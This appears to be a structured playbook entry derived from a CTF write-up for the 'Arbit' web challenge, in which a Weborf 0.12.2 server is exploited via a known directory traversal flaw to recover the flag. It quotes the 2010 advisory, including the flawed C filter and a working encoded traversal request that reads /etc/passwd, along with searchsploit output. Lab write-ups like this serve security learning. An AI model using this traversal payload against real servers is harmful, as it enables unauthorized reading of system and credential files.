# Arbit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE1A8E90007EE89B`
> Repository: siunam321/CTF-Writeups
> Original path: GuidePoint-Security-Oct27-2022/Web/Arbit/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/GuidePoint-Security-Oct27-2022/Web/Arbit/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** GuidePoint Security Oct 27 2022
**Difficulty:** 

## Description

Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance:

## Concept

Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance:

## Objective

Reproduce the documented solution for Arbit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag

## Tools

file, docker

## Phases

### flag_recovery: Find the flag

Home page: Hmm... Weborf/0.12.2. Let's search for public exploit via searchsploit: Oh! It's vulnerable to Directory Traversal. Let's mirror that txt file: 14925.txt: Let's copy and paste that payload! We found the flag!

Documented artifact:
Title: Weborf httpd <= 0.12.2 Directory Traversal Vulnerability
Date: Sep 6, 2010
Author:	Rew
Link: http://galileo.dmi.unict.it/wiki/weborf/doku.php
Version: 0.12.2
Tested On: Debian 5
CVE: N/A

=============================================================

Weborf httpd <= 0.12.2 suffers a directory traversal
vulnerability.  This vulnerability could allow
attackers to read arbitrary files and hak th3 plan3t.

instance.c : line 240-244
------------------------------
void modURL(char* url) {
    //Prevents the use of .. to access the whole filesystem  <-- ORLY?
    strReplace(url,"../",'\0');

    replaceEscape(url);
------------------------------

Exploit: GET /..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd

==============================================================

**Expected:** ┌──(root🌸siunam)-[~/ctf/GuidePoint-Security-Oct27-2022/Web/Arbit]
└─# searchsploit Weborf
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
weborf 0.12.2 - Directory Traversal                                  | linux/remote/14925.txt
[...]                                                                |
--------------------------------------------------------------------- ---------------------------------
...
┌──(root🌸siunam)-[~/ctf/GuidePoint-Security-Oct27-2022/Web/Arbit]
└─# searchsploit -m 14925

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `GuidePoint-Security-Oct27-2022/Web/Arbit/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/GuidePoint-Security-Oct27-2022/Web/Arbit/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
